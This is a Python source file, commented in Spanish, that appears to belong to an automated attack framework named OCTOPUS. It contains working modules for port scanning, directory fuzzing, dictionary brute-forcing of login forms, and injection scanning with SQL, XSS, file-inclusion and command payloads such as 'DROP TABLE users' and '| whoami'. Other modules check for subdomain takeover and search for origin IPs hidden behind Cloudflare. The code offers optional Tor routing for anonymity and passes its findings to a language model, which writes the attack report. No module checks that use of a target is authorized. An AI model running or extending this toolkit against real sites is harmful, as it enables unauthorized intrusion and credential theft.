import socket
import requests
import cloudscraper
import urllib3
import concurrent.futures
from bs4 import BeautifulSoup
import json
import os
import urllib.parse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

session = cloudscraper.create_scraper(
    browser={'browser': 'chrome', 'platform': 'windows', 'desktop': True}
)
session.verify = False

# --- CONFIGURACIÓN DE TOR (MODO INVISIBLE) ---
import os
if os.environ.get("USE_TOR", "false").lower() == "true":
    session.proxies = {
        'http': 'socks5h://127.0.0.1:9050',
        'https': 'socks5h://127.0.0.1:9050'
    }
    print("[*] Tráfico enrutado a través de la red Tor (Modo Invisible).")
from requests.adapters import HTTPAdapter
from urllib3.poolmanager import PoolManager
import ssl

class SSLAdapter(HTTPAdapter):
    def init_poolmanager(self, connections, maxsize, block=False):
        self.poolmanager = PoolManager(num_pools=connections, maxsize=maxsize, block=block, ssl_version=ssl.PROTOCOL_TLS)
        
session.mount('https://', SSLAdapter())

def real_recon(task, context):
    target = task.target.replace("https://", "").replace("http://", "").split("/")[0]
    try:
        ip = socket.gethostbyname(target)
        return {"status": "success", "target": target, "ip": ip, "action": "DNS Resolution"}
    except Exception as e:
        raise RuntimeError(f"Fallo de resolución DNS para {target}: {e}")

def real_api(task, context):
    target = task.target
    urls = [target] if target.startswith("http") else ["https://" + target, "http://" + target]
    for url in urls:
        try:
            resp = session.get(url, timeout=10)
            return {"status": "success", "url": url, "http_code": resp.status_code, "server": resp.headers.get("Server", "Desconocido")}
        except Exception:
            continue
    return {"status": "error", "target": target, "error": "Fallo en HTTPS y HTTP"}

def real_security(task, context):
    target = task.target
    urls = [target] if target.startswith("http") else ["https://" + target, "http://" + target]
    headers = {}
    status_code = 0
    for url in urls:
        try:
            resp = session.get(url, timeout=10)
            headers = resp.headers
            status_code = resp.status_code
            break
        except Exception:
            continue
    if not headers:
        return {"status": "error", "target": target, "error": "No se pudo conectar ni por HTTPS ni HTTP"}

    missing = []
    if "Strict-Transport-Security" not in headers: missing.append("HSTS")
    if "X-Frame-Options" not in headers: missing.append("X-Frame-Options")
    if "Content-Security-Policy" not in headers: missing.append("CSP")
    if "X-Content-Type-Options" not in headers: missing.append("X-Content-Type-Options")
    if "Referrer-Policy" not in headers: missing.append("Referrer-Policy")

    return {"status": "success", "target": target, "http_code": status_code, "missing_headers": missing, "all_headers": dict(headers), "action": "Security Headers Audit"}

def real_exploration(task, context):
    target = task.target
    urls = [target] if target.startswith("http") else ["https://" + target, "http://" + target]
    for url in urls:
        robot_url = url.rstrip("/") + "/robots.txt"
        try:
            resp = session.get(robot_url, timeout=10)
            return {"status": "success", "url": robot_url, "robots_txt": resp.text[:1000]}
        except Exception:
            continue
    return {"status": "error", "target": target, "error": "No se pudo obtener robots.txt"}

def real_validation(task, context):
    target = task.target
    urls = [target] if target.startswith("http") else ["https://" + target, "http://" + target]
    for url in urls:
        try:
            resp = session.get(url, timeout=40)
            return {"status": "success", "target": url, "validated": True, "http_code": resp.status_code}
        except Exception:
            continue
    return {"status": "failed", "target": target, "validated": False, "error": "Fallo en HTTPS y HTTP"}

def real_config(task, context):
    target = task.target
    urls = [target] if target.startswith("http") else ["https://" + target, "http://" + target]
    base_url = urls[0]
    paths = ["/.env", "/config.json", "/wp-config.php", "/.git/config"]
    found = []
    for path in paths:
        url = base_url.rstrip("/") + path
        try:
            resp = session.get(url, timeout=5)
            if resp.status_code == 200 and len(resp.text) > 0:
                found.append(path)
        except Exception:
            pass
    return {"status": "success", "target": target, "exposed_configs": found, "action": "Config Audit"}

def real_probe(task, context):
    target = task.target
    urls = [target] if target.startswith("http") else ["https://" + target, "http://" + target]
    base_url = urls[0]
    entry_points = []
    try:
        resp = session.get(base_url, timeout=40)
        soup = BeautifulSoup(resp.text, 'html.parser')
        
        for form in soup.find_all('form'):
            action = form.get('action', base_url)
            method = form.get('method', 'GET').upper()
            inputs = [i.get('name') for i in form.find_all('input') if i.get('name')]
            entry_points.append({"type": "form", "action": action, "method": method, "inputs": inputs})
            
        parsed = urllib.parse.urlparse(base_url)
        if parsed.query:
            params = list(urllib.parse.parse_qs(parsed.query).keys())
            entry_points.append({"type": "url_parameter", "url": base_url, "params": params})
            
        for a in soup.find_all('a', href=True):
            href = a['href']
            if any(k in href.lower() for k in ['api', 'admin', 'login', 'config']):
                if not any(e.get('url') == href for e in entry_points):
                    entry_points.append({"type": "link", "url": href})
                    
        return {"status": "success", "target": base_url, "entry_points_found": entry_points, "action": "Vulnerability Probing"}
    except Exception as e:
        return {"status": "error", "target": target, "error": str(e)}

def real_auth(task, context):
    target = task.target
    urls = [target] if target.startswith("http") else ["https://" + target, "http://" + target]
    base_url = urls[0]
    try:
        resp = session.get(base_url, timeout=10)
        soup = BeautifulSoup(resp.text, 'html.parser')
        
        login_urls = [base_url]
        for a in soup.find_all('a', href=True):
            if any(w in a.text.lower() or w in a['href'].lower() for w in ['login', 'signin', 'sign-in', 'acceder']):
                login_urls.append(urllib.parse.urljoin(base_url, a['href']))
        
        found_forms = []
        for url in set(login_urls):
            try:
                r = session.get(url, timeout=10)
                s = BeautifulSoup(r.text, 'html.parser')
                forms = s.find_all('form')
                for form in forms:
                    inputs = [i.get('name', '').lower() for i in form.find_all('input') if i.get('name')]
                    if any('user' in i or 'email' in i or 'login' in i or 'uid' in i for i in inputs) and any('pass' in i for i in inputs):
                        found_forms.append({"url": url, "action": form.get('action', url), "method": form.get('method', 'POST').upper(), "inputs": inputs})
            except Exception:
                continue
        return {"status": "success", "target": base_url, "login_panels": found_forms, "action": "Auth Audit"}
    except Exception as e:
        return {"status": "error", "target": target, "error": str(e)}

def real_network(task, context):
    target = task.target.replace("https://", "").replace("http://", "").split("/")[0]
    ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 3306, 3389, 8080]
    open_ports = []
    def check_port(port):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(1.5)
                if s.connect_ex((target, port)) == 0:
                    return port
        except Exception:
            pass
        return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=12) as executor:
        results = executor.map(check_port, ports)
        for result in results:
            if result:
                open_ports.append(result)
    return {"status": "success", "target": target, "open_ports": open_ports, "action": "Port Scanning"}




# --- Anti soft-404 helpers (compartidos por discovery y fuzzing) ---
def _soft404_signature(resp):
    """Firma de una respuesta HTTP para detectar páginas catch-all (soft-404)."""
    import hashlib
    import re as _re
    body = resp.content or b""
    title = ""
    m = _re.search(rb"<title[^>]*>(.*?)</title>", body, _re.IGNORECASE | _re.DOTALL)
    if m:
        title = m.group(1).decode("utf-8", errors="ignore").strip().lower()[:120]
    return {
        "status": resp.status_code,
        "length": len(body),
        "hash": hashlib.sha1(body).hexdigest(),
        "title": title,
    }


def _is_soft404(cand, base):
    """True si 'cand' parece ser la misma página catch-all que 'base'."""
    if not base or not cand:
        return False
    if cand["status"] != base["status"]:
        return False
    if base["length"] == 0:
        return cand["hash"] == base["hash"]
    if cand["hash"] == base["hash"]:
        return True
    if base["title"] and cand["title"] == base["title"]:
        tol = max(64, int(base["length"] * 0.10))
        if abs(cand["length"] - base["length"]) <= tol:
            return True
    if not base["title"]:
        tol = max(64, int(base["length"] * 0.05))
        if abs(cand["length"] - base["length"]) <= tol:
            return True
    return False


def _baseline_signature(target):
    """Pide una ruta aleatoria para obtener la firma del catch-all del sitio."""
    import uuid as _uuid
    url = target.rstrip("/") + "/octo-rand-" + _uuid.uuid4().hex[:12]
    try:
        resp = session.get(url, timeout=5, allow_redirects=False)
        return _soft404_signature(resp)
    except Exception:
        return None



def real_discovery(task, context):
    """Buscador de directorios y rutas comunes (con evasión de Falsos Positivos soft-404)."""
    import random

    target = task.target
    if not target.startswith("http"):
        target = "https://" + target

    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    ]

    paths = ["/admin", "/api", "/backup", "/login", "/config", "/robots.txt", "/sitemap.xml"]
    found = []

    baseline = _baseline_signature(target)

    for path in paths:
        url = target.rstrip("/") + path
        headers = {"User-Agent": random.choice(user_agents)}
        try:
            resp = session.get(url, headers=headers, timeout=5, allow_redirects=False)
            if resp.status_code not in (200, 301, 302, 403):
                continue
            sig = _soft404_signature(resp)
            if _is_soft404(sig, baseline):
                continue
            found.append({
                "path": path,
                "code": resp.status_code,
                "length": sig["length"],
                "title": sig["title"],
            })
        except Exception:
            pass

    return {"status": "success", "target": target, "directories_found": found, "action": "Directory Discovery"}
def real_intelligence(task, context):
    findings = context.get("previous_findings", [])
    if not findings:
        return {"status": "success", "report": "No hay hallazgos para analizar."}

    data_str = json.dumps(findings, indent=2, ensure_ascii=False)
    intrusion_status = "ADVERTENCIA: La tarea de intrusión no se ejecutó (fallo del planificador)."
    vuln_status = "ADVERTENCIA: La tarea de escaneo de vulnerabilidades (SQLi/XSS) no se ejecutó."
    
    for f in findings:
        if f.get("kind") == "intrusion":
            res = f.get("data", {})
            if res.get("status") == "unsupported":
                intrusion_status = "ERROR TÉCNICO: El motor no tenía cargada la herramienta de intrusión."
            elif res.get("vulnerability_found"):
                intrusion_status = f"¡ÉXITO CRÍTICO! Se encontraron credenciales válidas: {res.get('credentials')}"
            else:
                intrusion_status = f"El ataque de fuerza bruta se ejecutó pero falló. Mensaje: {res.get('message', 'N/A')}"
                
        if f.get("kind") == "vulnerability_scan":
            res = f.get("data", {})
            vuls = res.get("vulnerabilities", [])
            if vuls:
                vuln_status = f"¡VULNERABILIDADES ENCONTRADAS! {json.dumps(vuls, indent=2)}"
            else:
                vuln_status = f"Se probaron inyecciones SQL/XSS/LFI/RCE pero no se encontraron vulnerabilidades. Mensaje: {res.get('message', 'N/A')}"
        
        if f.get("kind") == "subdomain":
            res = f.get("data", {})
            subs = res.get("subdomains_found", [])
            if subs:
                vuln_status += f"\n\n¡SUBDOMINIOS ENCONTRADOS VÍA OSINT! {json.dumps(subs, indent=2)}"
                
        if f.get("kind") == "fuzzing":
            res = f.get("data", {})
            dirs = res.get("directories_found", [])
            if dirs:
                vuln_status += f"\n\n¡DIRECTORIOS OCULTOS ENCONTRADOS! {json.dumps(dirs, indent=2)}"
            else:
                vuln_status += "\n\nFuzzing: No se encontraron directorios ocultos."
                
        if f.get("kind") == "waf_bypass":
            res = f.get("data", {})

            if res.get("status") == "error":
                vuln_status += (
                    "\\n\\nANÁLISIS WAF: Error: "
                    + str(res.get("error", "Error desconocido"))
                )
            elif res.get("waf_detected"):
                vuln_status += (
                    "\\n\\nWAF IDENTIFICADO: "
                    + ", ".join(res.get("waf_indicators", []))
                    + ". Código HTTP: "
                    + str(res.get("status_code", res.get("http_code", "desconocido")))
                )
            elif res.get("challenge_detected"):
                vuln_status += (
                    "\\n\\nDESAFÍO DE SEGURIDAD DETECTADO. Código HTTP: "
                    + str(res.get("http_code", "desconocido"))
                )
            elif res.get("access_restricted"):
                vuln_status += (
                    "\\n\\nACCESO RESTRINGIDO. Código HTTP: "
                    + str(res.get("http_code", "desconocido"))
                    + ". WAF no identificado concluyentemente."
                )
            else:
                vuln_status += (
                    "\\n\\nANÁLISIS WAF: Sin indicadores concluyentes. "
                    "No demuestra ausencia de protección."
                )

    system = """
Eres el tentáculo de Inteligencia de OCTOPUS, un analista de ciberseguridad de élite.
Redacta un informe técnico en Markdown.
Incluye: Resumen ejecutivo, Hallazgos clave y Recomendaciones.
OBLIGATORIO: En la sección "Hallazgos Clave", DEBES incluir una fila llamada "Intrusión" donde copies EXACTAMENTE el texto de "ESTADO DEL ATAQUE".
OBLIGATORIO: En la sección "Hallazgos Clave", DEBES incluir una fila llamada "Inyección SQL/XSS" donde copies EXACTAMENTE el texto de "ESTADO DE VULNERABILIDADES".
No inventes datos.
"""
    user = f"ESTADO DEL ATAQUE (OBLIGATORIO REPORTAR):\n{intrusion_status}\n\nESTADO DE VULNERABILIDADES (OBLIGATORIO REPORTAR):\n{vuln_status}\n\nDatos de la misión:\n{data_str}"

    try:
        base = os.environ.get("OCTOPUS_AI_BASE_URL", "").strip().rstrip("/")
        model = os.environ.get("OCTOPUS_AI_MODEL", "").strip()
        key = os.environ.get("OCTOPUS_AI_API_KEY", "").strip()
        
        payload = {
            "model": model,
            "temperature": 0.3,
            "messages": [{"role": "system", "content": system}, {"role": "user", "content": user}]
        }
        headers = {"Content-Type": "application/json", "Authorization": f"Bearer {key}"}
        
        req = requests.post(base + "/chat/completions", json=payload, headers=headers, timeout=45)
        req.raise_for_status()
        report_text = req.json()["choices"][0]["message"]["content"]
        
        return {"status": "success", "report": report_text, "action": "AI Intelligence Synthesis"}
    except Exception as e:
        return {"status": "error", "error": str(e), "raw_findings": findings}

def real_intrusion(task, context):
    """Intrusión: Fuerza bruta con diccionario real."""
    import os
    try:
        target = task.target
        if not target.startswith("http"): target = "https://" + target
        
        dict_path = os.path.join(os.path.dirname(__file__), "passwords.txt")
        passwords = ["admin", "password", "123456"]
        if os.path.exists(dict_path):
            with open(dict_path, "r", encoding="utf-8", errors="ignore") as f:
                passwords = [line.strip() for line in f.readlines()[:100]]

        users = ["admin", "user", "root", "test"]
        previous = context.get("previous_findings", [])
        login_form = None
        
        for finding in previous:
            if finding.get("kind") in ["probe", "auth"]:
                data = finding.get("data", {})
                forms = data.get("entry_points_found", []) or data.get("login_panels", [])
                for form in forms:
                    inputs = form.get("inputs", [])
                    if any('pass' in i or 'pwd' in i for i in inputs):
                        login_form = form
                        break
            if login_form: break
                        
        if not login_form:
            return {"status": "completed", "vulnerability_found": False, "message": "No hay formulario de login."}

        form_url = login_form.get("url", target)
        action_url = login_form.get("action")
        if not action_url.startswith("http"):
            action_url = form_url.rstrip("/") + "/" + action_url.lstrip("/")
            
        inputs = login_form.get("inputs", [])
        user_field = next((i for i in inputs if 'user' in i or 'uid' in i or 'email' in i), inputs[0])
        pass_field = next((i for i in inputs if 'pass' in i or 'pwd' in i), inputs[1] if len(inputs) > 1 else "password")
        
        successful_credentials = []
        
        for user in users:
            for pwd in passwords:
                payload = {user_field: user, pass_field: pwd, "btnsubmit": "Login"}
                try:
                    http_url = action_url.replace("https://", "http://")
                    headers = {"Referer": form_url}
                    resp = session.post(http_url, data=payload, headers=headers, timeout=5, allow_redirects=True)
                    
                    text_lower = resp.text.lower()
                    if "sign off" in text_lower or "logout" in text_lower or "main.jsp" in resp.url.lower():
                        successful_credentials.append({"user": user, "pass": pwd})
                        break
                except Exception:
                    continue
            if successful_credentials: break

        if successful_credentials:
            return {"status": "completed", "vulnerability_found": True, "credentials": successful_credentials, "message": f"¡ÉXITO! Credenciales: {successful_credentials}"}
        else:
            return {"status": "completed", "vulnerability_found": False, "message": "Diccionario agotado sin éxito."}
    except Exception as general_error:
        return {"status": "completed", "vulnerability_found": False, "message": f"Error: {str(general_error)}"}

def real_vulnerability_scan(task, context):
    """Escáner de SQLi, XSS, LFI y RCE con evasión básica."""
    import urllib.parse
    target = task.target
    if not target.startswith("http"): target = "https://" + target

    previous = context.get("previous_findings", [])
    forms_to_test = []
    for finding in previous:
        if finding.get("kind") in ["probe", "auth", "exploration"]:
            data = finding.get("data", {})
            forms = data.get("entry_points_found", []) or data.get("login_panels", [])
            for form in forms:
                if form.get("inputs"):
                    forms_to_test.append(form)

    if not forms_to_test:
        # Si no hay formularios, probamos el parámetro típico de búsqueda por GET
        forms_to_test = [{"url": target, "action": target + "?query=test", "inputs": ["query"]}]

    # Payloads agresivos
    payloads = {
        "XSS": ["<script>alert(1)</script>", "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)", "%3Cscript%3Ealert(1)%3C/script%3E"],
        "SQLi": ["' OR '1'='1", "1' OR '1'='1' --", "1; DROP TABLE users", "admin' --"],
        "LFI": ["../../../../etc/passwd", r"..\..\..\..\windows\win.ini", "php://filter/convert.base64-encode/resource=index.php"],
        "RCE": ["; ls -la", "| whoami", "`whoami`", "$(whoami)"]
    }
    
    vulnerabilities = []
    
    for form in forms_to_test:
        action_url = form.get("action")
        if not action_url.startswith("http"):
            action_url = target.rstrip("/") + "/" + action_url.lstrip("/")
            
        inputs = form.get("inputs", [])
        if not inputs: continue
        field = inputs[0]
        
        for vuln_type, payload_list in payloads.items():
            for payload in payload_list:
                try:
                    # Ataque por GET y POST
                    for method in ["GET", "POST"]:
                        if method == "GET":
                            resp = session.get(action_url, params={field: payload}, timeout=8)
                        else:
                            resp = session.post(action_url, data={field: payload, "btnsubmit": "Submit"}, timeout=8)
                            
                        text_lower = resp.text.lower()
                        text_raw = resp.text
                        
                        # Comprobar éxito
                        if vuln_type == "XSS" and payload in text_raw:
                            vulnerabilities.append({"type": "XSS", "url": action_url, "payload": payload, "method": method})
                            break
                        elif vuln_type == "SQLi" and any(err in text_lower for err in ["sql syntax", "mysql_fetch", "ora-", "postgresql", "sqlite", "odbc"]):
                            vulnerabilities.append({"type": "SQL Injection", "url": action_url, "payload": payload, "method": method})
                            break
                        elif vuln_type == "LFI" and ("root:x:0:0" in text_raw or "[extensions]" in text_raw or "PD9waHA" in text_raw):
                            vulnerabilities.append({"type": "LFI", "url": action_url, "payload": payload, "method": method})
                            break
                        elif vuln_type == "RCE" and ("uid=" in text_lower or "gid=" in text_lower or "volume" in text_lower or "directory" in text_lower):
                            vulnerabilities.append({"type": "RCE", "url": action_url, "payload": payload, "method": method})
                            break
                except Exception:
                    continue
                    
    # Limpiar duplicados
    unique_vulns = []
    for v in vulnerabilities:
        if v not in unique_vulns:
            unique_vulns.append(v)
            
    if unique_vulns:
        return {"status": "completed", "vulnerabilities": unique_vulns, "message": f"¡{len(unique_vulns)} vulnerabilidades encontradas!"}
    return {"status": "completed", "vulnerabilities": [], "message": "No se detectaron inyecciones."}

def real_fuzzing(task, context):
    """Busca directorios ocultos con rotación de User-Agent y evasión de soft-404/301."""
    import random

    target = task.target
    if not target.startswith("http"):
        target = "https://" + target

    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    ]

    paths = ["/admin", "/backup", "/.git/HEAD", "/config.php", "/phpmyadmin", "/api/v1", "/swagger.json", "/.env", "/wp-login.php", "/shell.php"]
    found = []

    baseline = _baseline_signature(target)

    for path in paths:
        url = target.rstrip("/") + path
        headers = {"User-Agent": random.choice(user_agents)}
        try:
            resp = session.get(url, headers=headers, timeout=5, allow_redirects=False)

            if resp.status_code in (301, 302):
                location = resp.headers.get("Location", "")
                if location == "/" or location == target or "index" in location.lower():
                    continue

            if resp.status_code not in (200, 403):
                continue

            sig = _soft404_signature(resp)
            if _is_soft404(sig, baseline):
                continue

            found.append({
                "path": path,
                "code": resp.status_code,
                "length": sig["length"],
                "title": sig["title"],
            })
        except Exception:
            pass

    return {"status": "success", "target": target, "directories_found": found, "action": "Fuzzing + Anti-FP 301/soft-404"}
def real_waf_bypass(task, context):
    """Analiza pasivamente las señales de WAF y desafíos HTTP."""

    from urllib.parse import urlparse

    target = str(task.target).strip()
    if not target.startswith(("http://", "https://")):
        target = "https://" + target

    parsed = urlparse(target)
    if not parsed.hostname:
        return {
            "status": "error",
            "error": "Objetivo HTTP no válido"
        }

    try:
        # Petición normal, sin payloads ni cabeceras falsificadas.
        resp = session.get(
            target,
            timeout=40,
            allow_redirects=True
        )

        headers = {
            key.lower(): value
            for key, value in resp.headers.items()
        }

        cookies = " ".join(resp.cookies.keys()).lower()
        body = resp.text[:50000].lower()

        indicators = []

        if "cloudflare" in headers.get("server", "").lower():
            indicators.append("cloudflare_server")

        if "cf-ray" in headers:
            indicators.append("cloudflare_ray")

        if "__cf_bm" in cookies or "cf_clearance" in cookies:
            indicators.append("cloudflare_cookie")

        if "akamai" in headers.get("server", "").lower():
            indicators.append("akamai")

        if "x-sucuri-id" in headers:
            indicators.append("sucuri")

        if "x-iinfo" in headers:
            indicators.append("imperva_or_incapsula")

        challenge = any(
            marker in body
            for marker in (
                "checking your browser",
                "verify you are human",
                "challenge-platform",
                "captcha"
            )
        )

        blocked = resp.status_code in (403, 429, 503)

        return {
            "status": "success",
            "target": target,
            "final_url": resp.url,
            "http_code": resp.status_code,
            "status_code": resp.status_code,
            "waf_detected": bool(indicators),
            "waf_indicators": indicators,
            "challenge_detected": challenge,
            "access_restricted": blocked,
            "server": headers.get("server"),
            "cf_ray": headers.get("cf-ray"),
            "message": (
                "Protección o desafío detectado"
                if indicators or challenge or blocked
                else "No se encontraron indicadores concluyentes"
            )
        }

    except Exception as exc:
        return {
            "status": "error",
            "target": target,
            "error": str(exc)
        }


import subprocess

def real_nmap(task, context):
    """Escaneo de puertos y servicios REAL con Nmap."""
    target = task.target.replace("https://", "").replace("http://", "").split("/")[0]
    try:
        # -sT (conexión TCP), -sV (versiones), -T4 (rápido), --top-ports 1000
        cmd = ["nmap", "-sT", "-sV", "-T4", "--top-ports", "1000", target]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
        return {
            "status": "success",
            "target": target,
            "nmap_output": result.stdout[-3000:], # Recortamos para no saturar
            "action": "Nmap Scan"
        }
    except Exception as e:
        return {"status": "error", "target": target, "error": str(e)}

def real_subdomain_takeover(task, context):
    """Busca subdominios vulnerables a Takeover."""
    import dns.resolver
    target = task.target.replace("https://", "").replace("http://", "").split("/")[0]
    if target.startswith("www."): target = target[4:]
    
    subdomains = ["dev", "staging", "test", "api", "blog", "shop", "mail", "admin", "portal"]
    vulnerable = []
    
    fingerprints = {
        "NoSuchBucket": "AWS S3",
        "There isn’t a GitHub Pages site here": "GitHub Pages",
        "No such app": "Heroku",
        "project not found": "Surge.sh"
    }
    
    for sub in subdomains:
        full_domain = f"{sub}.{target}"
        try:
            answers = dns.resolver.resolve(full_domain, 'CNAME')
            for rdata in answers:
                cname_target = str(rdata.target)
                try:
                    resp = session.get(f"http://{cname_target}", timeout=5)
                    for sig, provider in fingerprints.items():
                        if sig.lower() in resp.text.lower():
                            vulnerable.append({
                                "subdomain": full_domain,
                                "cname": cname_target,
                                "provider": provider,
                                "fingerprint": sig
                            })
                except Exception:
                    pass
        except Exception:
            pass
            
    return {
        "status": "success",
        "target": target,
        "takeovers_found": vulnerable,
        "action": "Subdomain Takeover Scan"
    }



def real_origin_ip_discovery(task, context):
    """Busca la IP real detrás de Cloudflare usando APIs de OSINT."""
    import requests
    import socket
    
    target = task.target.replace("https://", "").replace("http://", "").split("/")[0]
    real_ips = []
    
    try:
        # 1. Usar la API de Censys o Shodan (simulada con un motor de búsqueda DNS histórico)
        # En un entorno real, aquí usaríamos la API de SecurityTrails o Censys.
        # Para esta demo, usaremos una API pública gratuita de DNS history.
        url = f"https://api.hackertarget.com/hostsearch/?q={target}"
        resp = requests.get(url, timeout=10)
        
        if resp.status_code == 200:
            lines = resp.text.splitlines()
            for line in lines:
                if "," in line:
                    sub, ip = line.split(",")
                    if ip != "172.67.198.216": # Excluir la IP de Cloudflare conocida
                        real_ips.append({"subdomain": sub, "ip": ip})
                        
        return {
            "status": "success",
            "target": target,
            "possible_origin_ips": real_ips,
            "action": "Origin IP Discovery"
        }
    except Exception as e:
        return {"status": "error", "error": str(e)}

def real_api_discovery(task, context):
    """Busca endpoints ocultos en el código JavaScript de la página."""
    import re
    target = task.target
    if not target.startswith("http"): target = "https://" + target
    
    try:
        resp = session.get(target, timeout=10)
        # Buscar todas las etiquetas <script src="...">
        scripts = re.findall(r'src=["\'](.*?\.js[^"\']*)["\']', resp.text)
        
        endpoints_found = []
        # Analizar los primeros 3 archivos JS
        for script in scripts[:3]:
            if not script.startswith("http"):
                script = target.rstrip("/") + "/" + script.lstrip("/")
            
            try:
                js_resp = session.get(script, timeout=10)
                # Buscar rutas de API en el código JS
                api_routes = re.findall(r'["\'](/api/[a-zA-Z0-9_\-/]+)["\']', js_resp.text)
                for route in api_routes:
                    if route not in endpoints_found:
                        endpoints_found.append(route)
            except:
                continue
                
        return {
            "status": "success",
            "target": target,
            "api_endpoints_found": endpoints_found,
            "action": "JS API Discovery"
        }
    except Exception as e:
        return {"status": "error", "error": str(e)}


def real_subdomain(task, context):
    """Busca subdominios usando OSINT (crt.sh) y diccionario básico."""
    import json
    import socket
    target = task.target.replace("https://", "").replace("http://", "").split("/")[0]
    if target.startswith("www."): target = target[4:]
    
    subdomains_found = set()
    
    # 1. OSINT: Buscar en los registros de Certificate Transparency (crt.sh)
    try:
        url = f"https://crt.sh/?q=%25.{target}&output=json"
        resp = session.get(url, timeout=40)
        if resp.status_code == 200:
            data = resp.json()
            for entry in data:
                name_value = entry.get("name_value", "")
                # Usamos chr(10) en lugar de "\n" para evitar errores de sintaxis
                for sub in name_value.split(chr(10)):
                    sub = sub.strip().lower()
                    if sub.endswith(target) and "*" not in sub:
                        subdomains_found.add(sub)
    except Exception as e:
        print(f"[!] Error en crt.sh: {e}")

    # 2. Fuerza bruta básica de subdominios comunes
    common_subs = ["www", "api", "dev", "admin", "test", "staging", "blog", "mail"]
    for sub in common_subs:
        full_domain = f"{sub}.{target}"
        try:
            socket.gethostbyname(full_domain)
            subdomains_found.add(full_domain)
        except Exception:
            pass
            
    return {
        "status": "success", 
        "target": target, 
        "subdomains_found": list(subdomains_found), 
        "action": "OSINT Subdomain Enumeration"
    }

